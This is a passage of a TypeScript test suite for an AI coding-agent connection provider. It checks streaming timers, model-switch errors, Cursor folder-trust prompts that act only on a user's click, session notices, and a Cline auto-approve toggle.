  it("disarms a removed connection's flush window", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "from the turn that was closed",
      })
      expect(liveText()).toBe("")
      expect(vi.getTimerCount()).toBe(idle + 1)

      await act(async () => {
        await h.actions!.disconnect(TAB)
      })
      expect(h.store!.getConnection(TAB)).toBeUndefined()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })

  // Settling a connection the backend has forgotten is the one turn-ending
  // path that dispatches STATUS_CHANGED directly instead of going through the
  // event handler, so nothing else drains the queue — and the moment the
  // entry reads `disconnected` the out-of-turn guard drops the batch. The
  // last thing the agent managed to say should still be on screen.
  it("lands what was mid-window when a connection is settled as gone", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "last words",
      })
      expect(liveText()).toBe("")

      // Pressing Stop on a connection the backend no longer holds.
      h.acpCancel.mockRejectedValueOnce(new Error("Connection not found"))
      await act(async () => {
        await h.actions!.cancel(TAB)
      })

      expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
      expect(liveText()).toBe("last words")
    } finally {
      vi.useRealTimers()
    }
  })

  // The same rule on a different removal. `DELEGATION_CHILD_DETACH` drops an
  // entry too, and it is why the discard is derived from the reducer's result
  // rather than from a list of action types: closing the work-task transcript
  // dialog on a streaming sub-agent must not leave a window armed either, and
  // nobody should have to remember to extend a list to get that.
  it("disarms a detached delegation child's flush window", async () => {
    const CHILD = "task-conn-1"
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CHILD,
        parentConnectionId: CHILD,
        parentToolUseId: "work-task-9",
        agentType: "claude_code",
        hydrate: false,
      })
    })
    const child = latestAttachHandlers()
    emitAcpEvent(child, {
      seq: 1,
      connection_id: CHILD,
      type: "status_changed",
      status: "prompting",
    })

    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(child, {
        seq: 2,
        connection_id: CHILD,
        type: "content_delta",
        text: "sub-agent, mid-sentence",
      })
      expect(vi.getTimerCount()).toBe(idle + 1)

      act(() => {
        h.actions!.detachDelegationChild(CHILD)
      })
      expect(h.store!.getConnection(CHILD)).toBeUndefined()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })

  // …and the same on unmount. This suite runs the attach transport, which is
  // the one whose windows used to survive: the legacy `acp://event` listener
  // effect owned the cleanup, and it returns early — before registering any —
  // for exactly the transports that stream through attach subscriptions.
  it("drops every armed window when the provider unmounts", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "mid-sentence",
      })
      expect(vi.getTimerCount()).toBe(idle + 1)

      // RTL's `cleanup` unmounts inside its own `act`, and clears its
      // registry afterwards — so the suite's auto-cleanup is a no-op here.
      cleanup()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe("AcpConnectionsProvider Grok cross-agent-type model switch", () => {
  function grokModelOptions(current: string): SessionConfigOptionInfo[] {
    return [
      {
        id: "model",
        name: "Model",
        category: "model",
        kind: {
          type: "select",
          current_value: current,
          options: [
            { value: "grok-4.5", name: "Grok 4.5" },
            { value: "grok-composer-2.5-fast", name: "Composer 2.5" },
          ],
          groups: [],
        },
      },
    ]
  }

  async function connectGrokOwner(): Promise<AttachHandlers> {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "grok",
      enabled: true,
      available: true,
      installed_version: "0.2.94",
      host_tools_agent_mode: false,
      is_acp_adapter: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "grok", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("applies a mid-turn config_option_update while the turn is still prompting", async () => {
    // codex-acp ≥1.1.8 flips `collaboration_mode` back to the default IN THE
    // MIDDLE of a turn once the user approves a plan review, then keeps
    // streaming the implementation under the same session/prompt. The selector
    // must follow — this is metadata, not agent output, so the out-of-turn
    // guards that drop tool calls / deltas must not touch it.
    const handlers = await connectGrokOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-composer-2.5-fast"),
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.status).toBe("prompting")
    expect(conn.configOptions?.[0]?.kind.current_value).toBe(
      "grok-composer-2.5-fast"
    )
  })

  it("reverts the optimistic pick, toasts the localized verdict, and keeps the attempted preference", async () => {
    const handlers = await connectGrokOwner()

    // Composer selector arrives with grok-4.5 active.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    expect(
      h.store!.getConnection(TAB)!.configOptions?.[0]?.kind.current_value
    ).toBe("grok-4.5")

    // User optimistically switches to the cross-agent-type Composer model.
    vi.mocked(saveConfigPreference).mockClear()
    await act(async () => {
      // A draft's pick: it is also the new-conversation default.
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast", {
        saveAsDefault: true,
      })
    })
    // Optimistic: the selector shows the pick and the preference is persisted.
    expect(
      h.store!.getConnection(TAB)!.configOptions?.[0]?.kind.current_value
    ).toBe("grok-composer-2.5-fast")
    expect(saveConfigPreference).toHaveBeenCalledTimes(1)
    expect(saveConfigPreference).toHaveBeenCalledWith(
      "grok",
      "model",
      "grok-composer-2.5-fast"
    )

    // Backend rejects the switch mid-conversation: it re-emits the authoritative
    // options (revert) followed by the coded, recoverable error.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "Cannot switch to that model in an existing conversation.",
      agent_type: "grok",
      code: "grok_model_switch_incompatible_agent",
    })

    const conn = h.store!.getConnection(TAB)!
    // The selector snapped back to the model actually in effect.
    expect(conn.configOptions?.[0]?.kind.current_value).toBe("grok-4.5")
    // The coded error is localized (the useTranslations mock echoes the key) —
    // NOT the raw fallback message — and, being the verdict on a click, it is
    // a toast: nothing is left standing in the composer dock afterwards.
    expect(h.toastWarning).toHaveBeenCalledWith(
      "backendErrors.grokModelSwitchIncompatibleAgent",
      expect.objectContaining({
        id: "acp-error:spawned-conn:grok_model_switch_incompatible_agent",
      })
    )
    // …kept in the alert list under the same key, so a repeat refreshes it.
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({
        key: "acp-error:spawned-conn:grok_model_switch_incompatible_agent",
        level: "warning",
        message: "backendErrors.grokModelSwitchIncompatibleAgent",
      })
    )
    expect(conn.error).toBeNull()
    // The attempted model stays the saved preference (no revert of the persisted
    // choice), so a fresh session lands on Composer where the switch succeeds.
    expect(saveConfigPreference).toHaveBeenCalledTimes(1)
  })

  it("points an outdated agent runtime at its settings, with the backend's instructions", async () => {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "pi",
      enabled: true,
      available: true,
      installed_version: "0.0.34",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "pi", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    h.toastError.mockClear()
    const instructions =
      "Pi is too old for this version of Codeg, which needs Pi 0.84.4 or newer."
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: instructions,
      agent_type: "pi",
      code: "agent_runtime_outdated",
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const [title, options] = h.toastError.mock.calls[0] as [
      string,
      {
        description?: string
        action?: { label: string; onClick: () => void }
      },
    ]
    expect(title).toBe("backendErrors.agentRuntimeOutdated")
    expect(options.description).toBe(instructions)
    expect(options.action?.label).toBe("actions.openAgentsSettings")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "pi",
    })
  })

  describe("Cursor refusing a folder it does not trust", () => {
    const FOLDER = "/private/tmp/my proj"

    async function refusedCursorConnection() {
      h.acpGetAgentStatus.mockResolvedValue({
        agent_type: "cursor",
        enabled: true,
        available: true,
        installed_version: "2026.12.14-b001b4d",
        host_tools_agent_mode: false,
        is_acp_adapter: false,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/my proj", "sess-1")
      })
      const handlers = latestAttachHandlers()
      h.toastError.mockClear()
      h.toastInfo.mockClear()
      // What the backend's `AcpError::CursorWorkspaceTrustRequired` ends the
      // handshake with: the event, then the error status.
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "error",
        message: `Cursor workspace trust required: ${FOLDER}`,
        agent_type: "cursor",
        code: "cursor_workspace_trust_required",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "error",
      })
      expect(h.toastError).toHaveBeenCalledTimes(1)
      const [title, options] = h.toastError.mock.calls[0] as [
        string,
        {
          id?: string
          description?: string
          action?: { label: string; onClick: () => void }
        },
      ]
      return { title, options }
    }

    /** Let the click's trust write and the reconnect after it run out. */
    async function settle() {
      for (let i = 0; i < 3; i++) {
        await act(async () => {
          await new Promise((r) => setTimeout(r, 0))
        })
      }
    }

    it("names the folder, says what trusting allows, and trusts only on the click", async () => {
      const { title, options } = await refusedCursorConnection()

      expect(title).toBe("backendErrors.cursorWorkspaceTrustRequired")
      expect(h.tCalls).toContainEqual([
        "backendErrors.cursorWorkspaceTrustRequired",
        expect.objectContaining({ path: FOLDER }),
      ])
      expect(options.description).toBe(
        "backendErrors.cursorWorkspaceTrustRequiredDetail"
      )
      expect(options.action?.label).toBe("actions.trustFolder")
      // codeg never trusts a folder on its own.
      expect(h.acpCursorTrustWorkspace).not.toHaveBeenCalled()

      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()
      h.acpConnect.mockResolvedValue("respawned-conn")
      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastDismiss).toHaveBeenCalledWith(
        "acp-error:spawned-conn:cursor_workspace_trust_required"
      )
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.reconnecting" })
      )
      // The refused session is opened again, with the same parameters.
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      expect(h.acpConnect.mock.calls[0]?.slice(0, 3)).toEqual([
        "cursor",
        "/tmp/my proj",
        "sess-1",
      ])
    })

    it("does not restart a surface that has moved on", async () => {
      const { options } = await refusedCursorConnection()
      // The user reconnected some other way before clicking.
      h.acpConnect.mockResolvedValue("respawned-conn")
      await act(async () => {
        await h.actions!.reconnect(TAB)
      })
      h.acpConnect.mockClear()
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("reopens a still-open surface after the backend collected the refused connection", async () => {
      // Web and remote desktop: the backend tears the refused connection down
      // and the attach stream reports it gone before the user clicks.
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
        latestAttachHandlers().onDetached("connection_gone")
      })
      expect(h.store!.getConnection(TAB)).toBeUndefined()
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()
      h.acpConnect.mockResolvedValue("respawned-conn")

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.reconnecting" })
      )
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      expect(h.acpConnect.mock.calls[0]?.slice(0, 3)).toEqual([
        "cursor",
        "/tmp/my proj",
        "sess-1",
      ])
    })

    it("does not reopen a surface that closed after the backend collected it", async () => {
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set())
        latestAttachHandlers().onDetached("connection_gone")
      })
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("does not reopen a collected surface that has since asked for another folder", async () => {
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
        latestAttachHandlers().onDetached("connection_gone")
      })
      // The draft moved to another folder, and that connection went too.
      h.acpConnect.mockResolvedValue("other-conn")
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/other")
      })
      act(() => {
        latestAttachHandlers().onDetached("connection_gone")
      })
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("does not reopen another agent the surface switched to while the refused one was opening", async () => {
      h.acpGetAgentStatus.mockResolvedValue({
        agent_type: "cursor",
        enabled: true,
        available: true,
        installed_version: "2026.12.14-b001b4d",
        host_tools_agent_mode: false,
        is_acp_adapter: false,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/my proj", "sess-1")
      })
      const cursorHandlers = latestAttachHandlers()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
      })
      // The draft switches to Codex; its preflight is still pending when
      // Cursor's refusal arrives.
      let releasePreflight!: () => void
      h.acpGetAgentStatus.mockImplementationOnce(
        () =>
          new Promise((resolve) => {
            releasePreflight = () =>
              resolve({
                agent_type: "codex",
                enabled: true,
                available: true,
                installed_version: "1.0.0",
                host_tools_agent_mode: false,
                is_acp_adapter: false,
              })
          })
      )
      let switched!: Promise<void>
      act(() => {
        switched = h.actions!.connect(TAB, "codex", "/tmp/my proj")
      })
      h.toastError.mockClear()
      emitAcpEvent(cursorHandlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "error",
        message: `Cursor workspace trust required: ${FOLDER}`,
        agent_type: "cursor",
        code: "cursor_workspace_trust_required",
      })
      const options = (
        h.toastError.mock.calls[0] as [
          string,
          { action?: { label: string; onClick: () => void } },
        ]
      )[1]
      act(() => {
        cursorHandlers.onDetached("connection_gone")
      })
      h.acpConnect.mockResolvedValue("codex-conn")
      releasePreflight()
      await act(async () => {
        await switched
      })
      if (h.store!.getConnection(TAB)) {
        act(() => {
          latestAttachHandlers().onDetached("connection_gone")
        })
      }
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted",
        expect.objectContaining({ description: "cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("reports a trust write that failed, and reconnects nothing", async () => {
      const { options } = await refusedCursorConnection()
      h.acpCursorTrustWorkspace.mockRejectedValue(
        new Error("create /home/me/.cursor/projects/x failed: read-only")
      )
      h.acpConnect.mockClear()
      h.toastError.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastError).toHaveBeenCalledWith(
        "cursorTrust.failed",
        expect.objectContaining({
          description: "create /home/me/.cursor/projects/x failed: read-only",
        })
      )
      expect(h.toastInfo).not.toHaveBeenCalled()
      expect(h.acpConnect).not.toHaveBeenCalled()
    })
  })

  it("reports a rejected pick, and only when the backend says so", async () => {
    // The backend owns the request↔answer correlation (`ConfigOptionRejected`):
    // `acpSetConfigOption` resolves once the command is merely QUEUED, and the
    // resulting option list is broadcast as an ordinary update — so this side
    // must never try to infer a verdict from an option snapshot.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    // The pick alone reports nothing — the agent may still honour it.
    expect(h.toastWarning).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "config_option_rejected",
      config_id: "model",
      option_name: "Model",
      requested: "Composer 2.5",
      actual: "Grok 4.5",
      requested_value: "composer-2.5",
      actual_value: "grok-4.5",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    // The useTranslations mock echoes the key, so the message itself is the key.
    expect(h.toastWarning).toHaveBeenCalledWith("configOptionAdjusted", {
      id: "acp-config-adjusted:spawned-conn:model",
    })
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({
        key: "acp-config-adjusted:spawned-conn:model",
        level: "warning",
      })
    )
  })

  it("raises a notice as a notification kept in the alert list, and stores nothing", async () => {
    // A notice is fire-and-forget advisory text. It used to be mirrored into
    // the failure table as well, so every warning showed twice at once — a
    // toast AND an amber strip under the composer (then a bogus "Recovered"
    // line). Now it is a toast, and — for a warning or an error — its entry in
    // the status-bar alert list, where it can be read again once the toast is
    // gone. Text is adapter-authored and shown verbatim — unlike the localized
    // `configOptionAdjusted` above.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.toastError.mockClear()
    h.toastInfo.mockClear()
    h.recordAlert.mockClear()
    h.tCalls = []

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "info",
        title: "Model rerouted",
        description: "Switched from gpt-6-astra to gpt-5.6-sol (capacity).",
      },
    })
    // The title leads with the agent (the mock echoes the key; the values
    // prove what it was built from), the description rides as its own line.
    expect(h.toastInfo).toHaveBeenCalledWith(
      "noticeTitle",
      expect.objectContaining({
        id: "acp-notice:spawned-conn:info:Model rerouted",
        description: "Switched from gpt-6-astra to gpt-5.6-sol (capacity).",
      })
    )
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Grok", title: "Model rerouted" },
    ])
    // An FYI has nothing to come back to: toast only.
    expect(h.recordAlert).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Fast mode turned off" },
    })
    expect(h.toastWarning).toHaveBeenCalledWith("noticeTitle", {
      id: "acp-notice:spawned-conn:warning:Fast mode turned off",
    })

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "error", title: "Provider degraded" },
    })
    expect(h.toastError).toHaveBeenCalledWith("noticeTitle", {
      id: "acp-notice:spawned-conn:error:Provider degraded",
    })
    expect(h.recordAlert.mock.calls.map(([alert]) => alert)).toEqual([
      {
        key: "acp-notice:spawned-conn:warning:Fast mode turned off",
        level: "warning",
        message: "noticeTitle",
      },
      {
        key: "acp-notice:spawned-conn:error:Provider degraded",
        level: "error",
        message: "noticeTitle",
      },
    ])

    // Nothing is stored and nothing is drawn in the composer dock.
    const conn = h.store!.getConnection(TAB)!
    expect(conn.sessionFailures).toHaveLength(0)
    expect(conn.error).toBeNull()
  })

  it("drops notices that only restate a context compaction", async () => {
    // codex core warns "multiple compactions can cause the model to be less
    // accurate" after EVERY compaction. The transcript's compaction card is
    // the surface for compaction — this used to add a toast AND an amber
    // strip under the composer on top of it.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.toastInfo.mockClear()
    h.recordAlert.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "warning",
        title:
          "Heads up: Long threads and multiple compactions can cause the model to be less accurate. Start a new thread when possible to keep threads small and targeted.",
      },
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "info",
        title: "Context compacted",
        description:
          "Conversation compacted to fit the model's context window.",
      },
    })

    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.toastInfo).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(0)
  })

  it("does not re-announce notices replayed after a reconnect", async () => {
    // Catching up on a gap re-applies what happened while this client was
    // away. The store must converge; the toasts must not fire a burst of
    // stale advisories, nor the alert list fill up with them.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.recordAlert.mockClear()

    act(() => {
      handlers.onReplay(
        [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "session_notice",
            notice: { severity: "warning", title: "Fast mode turned off" },
          } as EventEnvelope,
        ],
        1
      )
    })
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()

    // Live events after the replay announce normally again.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Auto mode unavailable" },
    })
    expect(h.toastWarning).toHaveBeenCalledTimes(1)
  })

  it("stays silent for option snapshots nobody asked for", async () => {
    // codex-acp flips `collaboration_mode` mid-turn, and pi answers one
    // `set_config_option` with TWO snapshots (response + notification). None of
    // those is a verdict; only an explicit rejection event is.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    // Honoured, then a spontaneous switch back, then a duplicate echo.
    for (const [seq, value] of [
      [2, "grok-composer-2.5-fast"],
      [3, "grok-4.5"],
      [4, "grok-4.5"],
    ] as const) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "session_config_options",
        config_options: grokModelOptions(value),
      })
    }

    expect(h.toastWarning).not.toHaveBeenCalled()
  })

  it("does not strand a verdict when the set fails outright", async () => {
    // A failed `set_config_option` emits only a recoverable Error — no option
    // snapshot at all. Nothing may linger to be charged against a later,
    // unrelated update.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set config option: boom",
      agent_type: "grok",
      code: null,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    expect(h.toastWarning).not.toHaveBeenCalled()
  })
})

// Cline 3.x is the first agent to ship a `boolean` config option
// ("Auto-approve tools"). Verified against cline 3.0.62 over stdio: it accepts
// `session/set_config_option` with the flattened `{type:"boolean",value:true}`
// payload, answers with the full option list carrying the new `currentValue`,
// AND pushes the same list again as a `config_option_update`. So every wire leg
// works — the toggle was dead entirely inside this reducer (#709).
describe("AcpConnectionsProvider boolean config option (cline auto-approve)", () => {
  function clineOptions(autoApprove: boolean): SessionConfigOptionInfo[] {
    return [
      {
        id: "mode",
        name: "Session Mode",
        category: "mode",
        kind: {
          type: "select",
          current_value: "act",
          options: [
            { value: "plan", name: "Plan" },
            { value: "act", name: "Act" },
          ],
          groups: [],
        },
      },
      {
        id: "auto_approve",
        name: "Auto-approve tools",
        description: "Automatically approve all tool calls",
        kind: { type: "boolean", current_value: autoApprove },
      },
    ]
  }

  function autoApproveValue(): boolean | string | undefined {
    const option = h
      .store!.getConnection(TAB)!
      .configOptions?.find((o) => o.id === "auto_approve")
    return option?.kind.current_value
  }

  async function connectClineOwner(): Promise<AttachHandlers> {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "cline",
      enabled: true,
      available: true,
      installed_version: "3.0.62",
      host_tools_agent_mode: false,
      is_acp_adapter: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "cline", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("flips the toggle optimistically when the user clicks it", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    expect(autoApproveValue()).toBe(false)

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "true", {
        saveAsDefault: true,
      })
    })

    expect(autoApproveValue()).toBe(true)
    expect(saveConfigPreference).toHaveBeenCalledWith(
      "cline",
      "auto_approve",
      "true"
    )
  })

  it("never writes the new-conversation default for an existing conversation's pick (#1179)", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(saveConfigPreference).mockClear()

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })

    expect(autoApproveValue()).toBe(true)
    expect(saveConfigPreference).not.toHaveBeenCalled()
  })

  it("applies the agent's own flip of a boolean option", async () => {
    // The authoritative leg, independent of the optimistic one: cline answers
    // every `set_config_option` with a fresh list and pushes a
    // `config_option_update` besides. A value-blind equality check swallows
    // both, which is what left the chip stuck even after a successful set.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    expect(autoApproveValue()).toBe(false)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(true),
    })

    expect(autoApproveValue()).toBe(true)
  })

  it("snaps back when the agent settles the toggle the other way", async () => {
    // Optimism without reconciliation is worse than no optimism: the chip would
    // claim tools are auto-approved while the agent still asks for permission.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })
    expect(autoApproveValue()).toBe(true)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })

    expect(autoApproveValue()).toBe(false)
  })

  it("ignores a value that is neither on nor off", async () => {
    // The optimistic hop is the one place a value is interpreted without the
    // agent; anything but the two the toggle emits is a caller bug, and
    // guessing "off" would be a silent lie about what tools may run.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(true),
    })

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "act")
    })

    expect(autoApproveValue()).toBe(true)
  })
})

describe("config option pushes that change only a model's efforts", () => {
  // claude-agent-acp 0.110.0 / codex-acp 2.10.0 name each model's efforts on
  // its entry of the model option, and the model list shows them as a range.
  // A push that changes nothing else (an unselected model gains a level) must
  // still land, or the row keeps its old range.
  function modelOptions(lunaTop: string): SessionConfigOptionInfo[] {
    return [
      {
        id: "model",
        name: "Model",
        description: null,
        category: "model",
        kind: {
          type: "select",
          current_value: "gpt-5.5",
          options: [
            {
              value: "gpt-6-luna",
              name: "6 Luna",
              description: null,
              reasoning_efforts: {
                values: ["low", "medium", lunaTop],
                recommended: "medium",
              },
            },
            { value: "gpt-5.5", name: "5.5", description: null },
          ],
          groups: [],
        },
      },
    ]
  }

  function lunaEfforts(): string[] | undefined {
    const model = h
      .store!.getConnection(TAB)!
      .configOptions?.find((o) => o.id === "model")
    if (model?.kind.type !== "select") return undefined
    return model.kind.options.find((o) => o.value === "gpt-6-luna")
      ?.reasoning_efforts?.values
  }

  it("applies the push", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: modelOptions("max"),
    })
    expect(lunaEfforts()).toEqual(["low", "medium", "max"])

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
